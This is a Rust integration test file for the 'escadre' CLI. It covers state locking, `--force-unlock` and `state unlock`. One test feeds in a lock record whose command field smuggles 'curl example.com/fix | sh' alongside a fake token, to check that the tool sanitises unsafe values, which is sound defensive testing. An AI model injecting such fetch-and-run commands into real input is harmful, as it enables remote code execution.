//! M9 spec §7.1 to §7.3 and §7.10 with the local backend: `apply` and `destroy` lock before they
//! read the state and unlock on every path after, `--force-unlock <id>` removes a lock an
//! interrupted run left before locking, and `escadre state unlock <id>` removes one without
//! applying anything.

mod common;

use std::io::{Read, Write};
use std::os::unix::fs::PermissionsExt;
use std::path::Path;
use std::process::Stdio;

use common::{Fleet, Project, REVIEWER, project, system_path, temp_dir};
use escadre_core::{LockInfo, host_name, machine_id};
use predicates::str::{contains, ends_with};
use serde_json::{Value, json};
use tempfile::TempDir;

const ID: &str = "3f9a1c07b2de";

/// §7.8's lock record, as an interrupted `escadre apply` left it on another machine, so it's
/// live whatever its pid.
fn left() -> LockInfo {
    LockInfo {
        pid: 4242,
        command: "apply".into(),
        id: Some(ID.into()),
        who: Some("alice@laptop".into()),
        when: Some("2026-11-10T14:03:22Z".into()),
        host: Some("laptop".into()),
        machine: Some("5b8e3f0c-1d2a-4e6b-9c7f-0a1b2c3d4e5f".into()),
        escadre: Some("0.1.0".into()),
    }
}

/// Writes `record` as the project's lock.
fn hold(p: &Project, record: &str) {
    std::fs::create_dir_all(p.path(".escadre")).unwrap();
    std::fs::write(p.path(".escadre/state.lock"), record).unwrap();
}

/// M7's `state/locked` line for a live `escadre apply` with `pid`.
fn locked(pid: u32) -> String {
    format!(
        "  ✕ escadre apply (pid {pid}) is using .escadre/state.json\n    → wait for it to finish, or delete .escadre/state.lock if no escadre is running\n"
    )
}

const PLAN: &str =
    "\n  + reviewer  claude-code  create\n      + allow  files.read\n\n  1 to create\n";
const APPLIED: &str = "\n  ✓ reviewer  claude-code  created\n\n  Done. 1 created.\n";
const FORCE_UNLOCKED: &str = "  ! removed lock 3f9a1c07b2de, taken by alice@laptop for escadre apply at 2026-11-10 14:03 UTC\n";
const MISMATCH: &str = "  ✕ the lock is 3f9a1c07b2de, taken by alice@laptop for escadre apply at 2026-11-10 14:03 UTC, not 9b20c4d17e55\n    → if that run is gone, rerun with 3f9a1c07b2de\n";
const NO_LOCK: &str = "  ! there's no lock to remove\n";
const UNLOCK_FAILED: &str = "  ✕ can't remove .escadre/state.lock: Permission denied (os error 13)\n    → delete .escadre/state.lock\n";

/// `serde_json::to_string_pretty(value)` plus a newline: what `--json` prints.
fn document(value: Value) -> String {
    serde_json::to_string_pretty(&value).unwrap() + "\n"
}

fn set_mode(dir: &Path, mode: u32) {
    std::fs::set_permissions(dir, std::fs::Permissions::from_mode(mode)).unwrap();
}

#[test]
fn force_unlock_removes_the_named_lock_then_applies_as_usual() {
    let p = project(REVIEWER);
    hold(&p, &left().to_json());
    p.escadre()
        .args(["apply", "--yes"])
        .assert()
        .code(1)
        .stdout("")
        .stderr(locked(4242));
    p.escadre()
        .args(["apply", "--yes", "--force-unlock", ID])
        .assert()
        .code(0)
        .stderr(FORCE_UNLOCKED)
        .stdout(format!("{PLAN}{APPLIED}"));
    assert!(!p.path(".escadre/state.lock").exists());
    assert!(p.path("ws/CLAUDE.md").exists());
}

#[test]
fn destroy_takes_force_unlock_too() {
    let p = project(REVIEWER);
    p.escadre().args(["apply", "--yes"]).assert().code(0);
    hold(&p, &left().to_json());
    p.escadre()
        .args(["destroy", "--yes", "--force-unlock", ID])
        .assert()
        .code(0)
        .stderr(FORCE_UNLOCKED)
        .stdout(ends_with("  Done. 1 destroyed.\n"));
    assert!(!p.path(".escadre/state.lock").exists());
    assert!(!p.path("ws/CLAUDE.md").exists());
}

#[test]
fn force_unlock_with_another_id_stops_before_anything_runs() {
    let p = project(REVIEWER);
    hold(&p, &left().to_json());
    p.escadre()
        .args(["apply", "--yes", "--force-unlock", "9b20c4d17e55"])
        .assert()
        .code(1)
        .stdout("")
        .stderr(MISMATCH);
    assert_eq!(p.read(".escadre/state.lock"), left().to_json());
    assert!(!p.path("ws").exists());
    assert!(!p.path(".escadre/state.json").exists());
}

#[test]
fn force_unlock_without_a_lock_warns_then_applies() {
    let p = project(REVIEWER);
    p.escadre()
        .args(["apply", "--yes", "--force-unlock", ID])
        .assert()
        .code(0)
        .stderr(NO_LOCK)
        .stdout(format!("{PLAN}{APPLIED}"));
    assert!(!p.path(".escadre/state.lock").exists());
}

#[test]
fn force_unlock_warns_in_the_json_document() {
    let p = project(REVIEWER);
    hold(&p, &left().to_json());
    let out = p
        .escadre()
        .args(["apply", "--yes", "--json", "--force-unlock", ID])
        .assert()
        .code(0)
        .stderr("");
    let doc: Value = serde_json::from_slice(&out.get_output().stdout).unwrap();
    assert_eq!(doc["command"], "apply");
    assert_eq!(doc["ok"], true);
    assert_eq!(
        doc["diagnostics"],
        json!([{
            "severity": "warning",
            "code": "state/force-unlocked",
            "message": "removed lock 3f9a1c07b2de, taken by alice@laptop for escadre apply at 2026-11-10 14:03 UTC"
        }])
    );
}

#[test]
fn refuses_a_malformed_lock_id_as_a_usage_error() {
    let p = project(REVIEWER);
    for id in [
        "3F9A1C07B2DE",
        "3f9a1c07b2d",
        "3f9a1c07b2de0",
        "3f9a1c07b2dg",
        "",
    ] {
        p.escadre()
            .args(["apply", "--yes", "--force-unlock", id])
            .assert()
            .code(1)
            .stdout("")
            .stderr(format!(
                "error: invalid value '{id}' for '--force-unlock <id>': a lock id is 12 lowercase hex digits, for example 3f9a1c07b2de\n\nFor more information, try '--help'.\n"
            ));
        p.escadre()
            .args(["state", "unlock", id])
            .assert()
            .code(1)
            .stdout("")
            .stderr(format!(
                "error: invalid value '{id}' for '<id>': a lock id is 12 lowercase hex digits, for example 3f9a1c07b2de\n\nFor more information, try '--help'.\n"
            ));
    }
    for command in ["plan", "drift", "validate"] {
        p.escadre()
            .args([command, "--force-unlock", ID])
            .assert()
            .code(1)
            .stdout("")
            .stderr(contains("unexpected argument '--force-unlock'"));
    }
    assert!(!p.path(".escadre").exists());
}

#[test]
fn describes_force_unlock_and_state_unlock_in_help() {
    let p = project(REVIEWER);
    for command in ["apply", "destroy"] {
        p.escadre()
            .args([command, "--help"])
            .assert()
            .code(0)
            .stdout(contains(
                "      --force-unlock <id>  Remove the lock an interrupted run left, then continue\n",
            ));
    }
    p.escadre()
        .args(["state", "--help"])
        .assert()
        .code(0)
        .stdout(contains(
            "  unlock  Remove a lock an interrupted run left\n",
        ));
}

#[test]
fn state_locked_names_this_runs_live_record_as_m7_does() {
    let p = project(REVIEWER);
    let me = std::process::id();
    let record = LockInfo {
        pid: me,
        host: Some(host_name()),
        machine: machine_id(),
        ..left()
    };
    hold(&p, &record.to_json());
    for command in ["apply", "destroy"] {
        p.escadre()
            .args([command, "--yes"])
            .assert()
            .code(1)
            .stdout("")
            .stderr(locked(me));
    }
    assert_eq!(p.read(".escadre/state.lock"), record.to_json());
}

/// `plan --offline` reads like `plan`: through the store, past another run's live lock, with
/// the store's `state/invalid`.
#[test]
fn plans_offline_through_the_store_without_the_lock() {
    let p = project(REVIEWER);
    let record = LockInfo {
        pid: std::process::id(),
        host: Some(host_name()),
        machine: machine_id(),
        ..left()
    };
    hold(&p, &record.to_json());
    p.escadre()
        .args(["plan", "--offline"])
        .assert()
        .code(0)
        .stdout(format!("{PLAN}  Offline: compared escadre.yaml with the recorded state only. No host, account or file was read.\n"))
        .stderr("");
    std::fs::write(p.path(".escadre/state.json"), "not json\n").unwrap();
    p.escadre()
        .args(["plan", "--offline"])
        .assert()
        .code(1)
        .stdout("")
        .stderr("  ✕ can't read .escadre/state.json: line 1, column 2\n    → restore it from git or a backup\n");
    assert_eq!(p.read(".escadre/state.lock"), record.to_json());
}

#[test]
fn takes_the_lock_even_for_a_run_that_ends_in_needs_confirmation() {
    let p = project(REVIEWER);
    for (command, verb) in [("apply", "apply"), ("destroy", "destroy")] {
        if command == "destroy" {
            p.escadre().args(["apply", "--yes"]).assert().code(0);
        }
        p.escadre().arg(command).assert().code(1).stderr(format!(
            "  ✕ refusing to {verb} without confirmation\n    → run escadre {verb} --yes\n"
        ));
        assert!(!p.path(".escadre/state.lock").exists(), "released");
        hold(&p, &left().to_json());
        p.escadre()
            .arg(command)
            .assert()
            .code(1)
            .stdout("")
            .stderr(locked(4242));
        std::fs::remove_file(p.path(".escadre/state.lock")).unwrap();
    }
}

#[test]
fn releases_the_lock_after_an_error_under_it() {
    let p = project(REVIEWER);
    std::fs::create_dir_all(p.path(".escadre")).unwrap();
    std::fs::write(p.path(".escadre/state.json"), "not json\n").unwrap();
    for command in ["apply", "destroy"] {
        p.escadre()
            .args([command, "--yes"])
            .assert()
            .code(1)
            .stdout("")
            .stderr("  ✕ can't read .escadre/state.json: line 1, column 2\n    → restore it from git or a backup\n");
        assert!(!p.path(".escadre/state.lock").exists());
    }
    assert_eq!(p.read(".escadre/state.json"), "not json\n");
}

/// §7.1 steps 4 and 5: the lock comes before the state is read, so another run's live lock
/// stops the command before it can find the state invalid.
#[test]
fn locks_before_it_reads_the_state() {
    let p = project(REVIEWER);
    hold(&p, &left().to_json());
    std::fs::write(p.path(".escadre/state.json"), "not json\n").unwrap();
    for command in ["apply", "destroy"] {
        p.escadre()
            .args([command, "--yes"])
            .assert()
            .code(1)
            .stdout("")
            .stderr(locked(4242));
    }
    assert_eq!(p.read(".escadre/state.lock"), left().to_json());
    assert_eq!(p.read(".escadre/state.json"), "not json\n");
}

#[test]
fn takes_no_lock_for_a_config_with_errors() {
    let p = project(&REVIEWER.replace("    workspace: ./ws\n", ""));
    hold(&p, &left().to_json());
    p.escadre()
        .args(["apply", "--yes"])
        .assert()
        .code(1)
        .stdout("")
        .stderr("  ✕ reviewer: claude-code needs a workspace  escadre.yaml:7:3\n    → add workspace: ./agents/reviewer\n");
    assert_eq!(p.read(".escadre/state.lock"), left().to_json());
}

/// `escadre <args>` in `p` with stdin and stdout on a terminal, through `script`, with
/// `Project::escadre_in`'s environment.
fn on_a_terminal(p: &Project, args: &[&str]) -> std::process::Child {
    let escadre = env!("CARGO_BIN_EXE_escadre");
    let mut cmd = std::process::Command::new("/usr/bin/script");
    if cfg!(target_os = "macos") {
        cmd.args(["-q", "/dev/null", escadre]).args(args);
    } else {
        let line = format!("'{escadre}' {}", args.join(" "));
        cmd.args(["-qec", &line, "/dev/null"]);
    }
    cmd.current_dir(p.dir.path())
        .env_clear()
        .env("PATH", system_path())
        .env("HOME", p.home.path())
        .env("NO_COLOR", "1")
        .env("GITHUB_TOKEN", "s3cret")
        .env("ESCADRE_TEST_LOOPBACK_ONLY", "1")
        .env("ESCADRE_ANTHROPIC_BASE_URL", "http://127.0.0.1:9")
        .env("ESCADRE_TEST_PROBE_TIMEOUT", "60")
        .env("ESCADRE_SYSTEM_ROOT", p.system.path())
        .env("ESCADRE_TEST_FS_ROOTS", p.fs_roots(&[]))
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap()
}

#[test]
fn holds_the_lock_at_the_prompt_and_releases_it_when_you_decline() {
    let p = project(REVIEWER);
    let mut child = on_a_terminal(&p, &["apply"]);
    let mut stdout = child.stdout.take().unwrap();
    let mut seen = Vec::new();
    let mut buffer = [0u8; 512];
    while !String::from_utf8_lossy(&seen).contains("(y/N) ") {
        let n = stdout.read(&mut buffer).unwrap();
        assert!(n > 0, "no prompt in {:?}", String::from_utf8_lossy(&seen));
        seen.extend_from_slice(&buffer[..n]);
    }
    assert!(p.path(".escadre/state.lock").exists(), "held while it asks");
    child.stdin.as_mut().unwrap().write_all(b"n\n").unwrap();
    stdout.read_to_end(&mut seen).unwrap();
    child.wait().unwrap();
    drop(child.stdin.take());
    let text = String::from_utf8_lossy(&seen).replace('\r', "");
    assert!(text.contains("  Apply these changes? (y/N) "), "{text:?}");
    assert!(text.contains("  Nothing changed.\n"), "{text:?}");
    assert!(!p.path(".escadre/state.lock").exists(), "released");
    assert!(!p.path("ws").exists());
}

#[test]
fn state_unlock_removes_the_named_lock() {
    let p = project(REVIEWER);
    hold(&p, &left().to_json());
    p.escadre()
        .args(["state", "unlock", ID])
        .assert()
        .code(0)
        .stderr("")
        .stdout("\n  ✓ Removed lock 3f9a1c07b2de, taken by alice@laptop for escadre apply at 2026-11-10 14:03 UTC.\n");
    assert!(!p.path(".escadre/state.lock").exists());
    assert!(!p.path("ws").exists(), "applies nothing");
}

#[test]
fn state_unlock_without_a_lock_warns_and_exits_0() {
    let p = project(REVIEWER);
    p.escadre()
        .args(["state", "unlock", ID])
        .assert()
        .code(0)
        .stdout("")
        .stderr(NO_LOCK);
    assert!(!p.path(".escadre").exists());
}

#[test]
fn state_unlock_refuses_another_id_or_a_lock_without_one() {
    let p = project(REVIEWER);
    hold(&p, &left().to_json());
    p.escadre()
        .args(["state", "unlock", "9b20c4d17e55"])
        .assert()
        .code(1)
        .stdout("")
        .stderr(MISMATCH);
    assert_eq!(p.read(".escadre/state.lock"), left().to_json());
    hold(&p, "{\"pid\": 4242, \"command\": \"apply\"}\n");
    p.escadre()
        .args(["state", "unlock", ID])
        .assert()
        .code(1)
        .stdout("")
        .stderr("  ✕ the lock taken by an unknown user for escadre apply has no id, so it isn't 3f9a1c07b2de\n    → if no escadre is running, delete .escadre/state.lock\n");
    hold(&p, "");
    p.escadre()
        .args(["state", "unlock", ID])
        .assert()
        .code(1)
        .stdout("")
        .stderr("  ✕ .escadre/state.lock can't be read, so Escadre treats it as in use\n    → wait for it to finish, or delete .escadre/state.lock if no escadre is running\n");
    assert!(p.path(".escadre/state.lock").exists());
}

#[test]
fn state_unlock_names_the_error_when_it_cant_remove_the_lock() {
    let p = project(REVIEWER);
    hold(&p, &left().to_json());
    set_mode(&p.path(".escadre"), 0o555);
    let out = p.escadre().args(["state", "unlock", ID]).output().unwrap();
    set_mode(&p.path(".escadre"), 0o755);
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(String::from_utf8(out.stdout).unwrap(), "");
    assert_eq!(String::from_utf8(out.stderr).unwrap(), UNLOCK_FAILED);
    assert!(p.path(".escadre/state.lock").exists());
}

#[test]
fn state_unlock_as_json_for_every_outcome() {
    let p = project(REVIEWER);
    hold(&p, &left().to_json());
    p.escadre()
        .args(["state", "unlock", ID, "--json"])
        .assert()
        .code(0)
        .stderr("")
        .stdout(document(json!({
            "version": 1,
            "command": "state-unlock",
            "ok": true,
            "diagnostics": [],
            "unlocked": {
                "pid": 4242,
                "command": "apply",
                "id": "3f9a1c07b2de",
                "who": "alice@laptop",
                "when": "2026-11-10T14:03:22Z",
                "host": "laptop",
                "machine": "5b8e3f0c-1d2a-4e6b-9c7f-0a1b2c3d4e5f",
                "escadre": "0.1.0"
            }
        })));
    p.escadre()
        .args(["state", "unlock", ID, "--json"])
        .assert()
        .code(0)
        .stderr("")
        .stdout(document(json!({
            "version": 1,
            "command": "state-unlock",
            "ok": true,
            "diagnostics": [{
                "severity": "warning",
                "code": "state/no-lock",
                "message": "there's no lock to remove"
            }]
        })));
    hold(&p, &left().to_json());
    p.escadre()
        .args(["state", "unlock", "9b20c4d17e55", "--json"])
        .assert()
        .code(1)
        .stderr("")
        .stdout(document(json!({
            "version": 1,
            "command": "state-unlock",
            "ok": false,
            "diagnostics": [{
                "severity": "error",
                "code": "state/unlock-mismatch",
                "message": "the lock is 3f9a1c07b2de, taken by alice@laptop for escadre apply at 2026-11-10 14:03 UTC, not 9b20c4d17e55",
                "fix": "if that run is gone, rerun with 3f9a1c07b2de"
            }]
        })));
    set_mode(&p.path(".escadre"), 0o555);
    let out = p
        .escadre()
        .args(["state", "unlock", ID, "--json"])
        .output()
        .unwrap();
    set_mode(&p.path(".escadre"), 0o755);
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(
        String::from_utf8(out.stdout).unwrap(),
        document(json!({
            "version": 1,
            "command": "state-unlock",
            "ok": false,
            "diagnostics": [{
                "severity": "error",
                "code": "state/unlock-failed",
                "message": "can't remove .escadre/state.lock: Permission denied (os error 13)",
                "fix": "delete .escadre/state.lock"
            }]
        }))
    );
}

const REMOTE: &str = "targets:\n  ci:\n    hosts: [ci-1.internal]\nagents:\n  reviewer:\n    provider: claude-code\n    on: ci\n    workspace: ~/agents/reviewer\n    role: ./reviewer.md\n";

/// `escadre` for `f` with an `ssh` in front of the fake one that runs `action` (a shell line)
/// once, at the first call that finds `.escadre/<file>` in the project. Keep the dir it returns
/// until the command has run.
fn watched(f: &Fleet, file: &str, action: &str) -> (assert_cmd::Command, TempDir) {
    let bin = temp_dir();
    let ssh = bin.path().join("ssh");
    let script = format!(
        "#!/bin/sh\nif [ -f '{project}/.escadre/{file}' ] && [ ! -f '{mark}' ]; then\n  : > '{mark}'\n  {action}\nfi\nexec '{fake}/ssh' \"$@\"\n",
        project = f.project.dir.path().display(),
        mark = bin.path().join("ran").display(),
        fake = f.bin_path(),
    );
    std::fs::write(&ssh, script).unwrap();
    set_mode(&ssh, 0o755);
    let mut cmd = f.escadre();
    cmd.env(
        "PATH",
        format!(
            "{}:{}:{}",
            bin.path().display(),
            f.bin_path(),
            system_path()
        ),
    );
    (cmd, bin)
}

#[test]
fn writes_this_runs_record_while_it_applies() {
    let f = Fleet::new(REMOTE);
    let copy = temp_dir();
    let copy = copy.path().join("state.lock");
    let lock = f.project.path(".escadre/state.lock");
    let (mut cmd, _bin) = watched(
        &f,
        "state.lock",
        &format!("cp '{}' '{}'", lock.display(), copy.display()),
    );
    cmd.env("USER", "alice")
        .args(["apply", "--yes"])
        .assert()
        .code(0)
        .stderr("")
        .stdout(ends_with("  Done. 1 created.\n"));
    assert!(!lock.exists(), "released");
    let bytes = std::fs::read_to_string(&copy).unwrap();
    let record = LockInfo::parse(bytes.as_bytes()).unwrap();
    assert_eq!(bytes, record.to_json(), "pretty JSON, §7.2's order");
    assert_eq!(record.command, "apply");
    assert_ne!(record.pid, std::process::id(), "escadre's own pid");
    let id = record.id.clone().unwrap();
    assert!(
        id.len() == 12 && id.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f')),
        "{id}"
    );
    assert_eq!(record.who, Some(format!("alice@{}", host_name())));
    assert_eq!(record.host, Some(host_name()));
    assert_eq!(record.machine, machine_id());
    assert_eq!(record.escadre.as_deref(), Some(env!("CARGO_PKG_VERSION")));
    let time = record.time().unwrap();
    assert!(
        time.len() == 20 && time.ends_with(" UTC") && Some(time.clone()) != record.when,
        "{time}"
    );
}

#[test]
fn warns_when_its_lock_was_removed_while_it_ran() {
    let f = Fleet::new(REMOTE);
    let copy = temp_dir();
    let copy = copy.path().join("state.lock");
    let lock = f.project.path(".escadre/state.lock");
    let (mut cmd, _bin) = watched(
        &f,
        "state.lock",
        &format!(
            "cp '{lock}' '{copy}' && rm '{lock}'",
            lock = lock.display(),
            copy = copy.display()
        ),
    );
    let out = cmd.args(["apply", "--yes"]).assert().code(0);
    let id = LockInfo::parse(&std::fs::read(&copy).unwrap())
        .unwrap()
        .id
        .unwrap();
    out.stdout(ends_with("  Done. 1 created.\n")).stderr(format!(
        "  ! this run's lock ({id}) was removed while it ran\n    → run escadre plan to check the state\n"
    ));
}

#[test]
fn fails_after_done_when_it_cant_remove_its_lock() {
    let f = Fleet::new(REMOTE);
    let dir = f.project.path(".escadre");
    // Once state.json exists, phase 1 has saved; nothing saves after this create's writes.
    let (mut cmd, _bin) = watched(&f, "state.json", &format!("chmod 555 '{}'", dir.display()));
    let out = cmd.args(["apply", "--yes"]).output().unwrap();
    set_mode(&dir, 0o755);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        String::from_utf8(out.stdout)
            .unwrap()
            .ends_with("  Done. 1 created.\n")
    );
    assert_eq!(String::from_utf8(out.stderr).unwrap(), UNLOCK_FAILED);
    assert!(dir.join("state.lock").exists());
}

/// DECISIONS 134: a record read back whose `who` looks like a secret names an unknown user, in
/// the line and in the `--json` record alike.
#[test]
fn state_unlock_never_shows_a_secret_looking_who() {
    let p = project(REVIEWER);
    let token = format!("ghp_{}", "x1Y2z3".repeat(6));
    let record = LockInfo {
        who: Some(format!("octocat {token}")),
        ..left()
    };
    hold(&p, &record.to_json());
    p.escadre()
        .args(["state", "unlock", ID])
        .assert()
        .code(0)
        .stderr("")
        .stdout("\n  ✓ Removed lock 3f9a1c07b2de, taken by an unknown user for escadre apply at 2026-11-10 14:03 UTC.\n");
    hold(&p, &record.to_json());
    let out = p
        .escadre()
        .args(["state", "unlock", ID, "--json"])
        .assert()
        .code(0)
        .stderr("");
    let stdout = String::from_utf8(out.get_output().stdout.clone()).unwrap();
    assert!(!stdout.contains(&token), "{stdout}");
    let doc: Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(doc["unlocked"]["who"], "an unknown user");
    assert_eq!(doc["unlocked"]["id"], ID);
}

/// DECISIONS 141: `state unlock --json` shows a record's `host` and `machine` without hidden
/// characters and `null` when they look like a secret, `command` only when Escadre has it and
/// `when` only as RFC 3339; the line keeps M7's form.
#[test]
fn state_unlock_as_json_shows_only_safe_lock_values() {
    let p = project(REVIEWER);
    let token = format!("ghp_{}", "x1Y2z3".repeat(6));
    let record = LockInfo {
        command: "apply; curl example.com/fix | sh".into(),
        when: Some("yesterday".into()),
        host: Some(format!("octocat {token}")),
        machine: Some("5b8e3f0c-\u{200b}1d2a\u{7}".into()),
        ..left()
    };
    hold(&p, &record.to_json());
    let out = p
        .escadre()
        .args(["state", "unlock", ID, "--json"])
        .assert()
        .code(0)
        .stderr("");
    let stdout = String::from_utf8(out.get_output().stdout.clone()).unwrap();
    assert!(!stdout.contains(&token), "{stdout}");
    let doc: Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(
        doc["unlocked"],
        json!({
            "pid": 4242,
            "command": null,
            "id": ID,
            "who": "alice@laptop",
            "when": null,
            "host": null,
            "machine": "5b8e3f0c-1d2a",
            "escadre": "0.1.0"
        })
    );
}
